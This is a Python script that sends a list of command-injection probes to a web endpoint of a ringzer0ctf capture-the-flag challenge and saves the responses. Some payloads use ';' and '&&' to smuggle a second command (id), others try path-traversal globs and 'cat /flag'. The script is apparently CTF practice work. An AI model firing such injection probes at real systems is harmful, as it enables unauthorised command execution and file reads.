#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import html
import re
import sys
import urllib.parse
from pathlib import Path
from urllib.error import HTTPError
from urllib.request import Request, urlopen


URL = "http://challenges.ringzer0ctf.com:10346/make.php"
OUT = Path(__file__).resolve().parent / "probe_make_output"


def post(command: str) -> tuple[int, str, dict[str, str]]:
    data = urllib.parse.urlencode({"command": command}).encode()
    req = Request(
        URL,
        data=data,
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "codex-ctf-probe/1.0",
        },
    )
    try:
        with urlopen(req, timeout=15) as resp:
            body = resp.read().decode("utf-8", "replace")
            return resp.status, body, dict(resp.headers.items())
    except HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        return exc.code, body, dict(exc.headers.items())


def pre_text(body: str) -> str:
    m = re.search(r"<pre>(.*?)</pre>", body, flags=re.S | re.I)
    if not m:
        return ""
    return html.unescape(re.sub(r"<.*?>", "", m.group(1))).strip()


def main() -> int:
    OUT.mkdir(exist_ok=True)
    commands = [
        "/h0h0h0/mkgf",
        "/h0h0h0/mkgf *",
        "/h0h0h0/mkgf /*",
        "/h0h0h0/mkgf /h0h0h0/*",
        "/h0h0h0/mkgf /h0h0h0/.*",
        "/h0h0h0/mkgf flag",
        "/h0h0h0/mkgf FLAG-*",
        "/h0h0h0/mkgf ../../*",
        "/h0h0h0/mkgf;id",
        "/h0h0h0/mkgf && id",
        "/bin/ls",
        "id",
        "cat /flag",
        "ls /",
    ]
    for i, command in enumerate(commands):
        status, body, headers = post(command)
        digest = hashlib.sha256(body.encode()).hexdigest()
        (OUT / f"{i:02d}.html").write_text(body, encoding="utf-8")
        print(f"=== {i:02d} {command!r} ===")
        print(f"status={status} len={len(body)} sha256={digest} location={headers.get('Location','')}")
        print(pre_text(body) or "(empty pre)")
        print()
    return 0


if __name__ == "__main__":
    sys.exit(main())
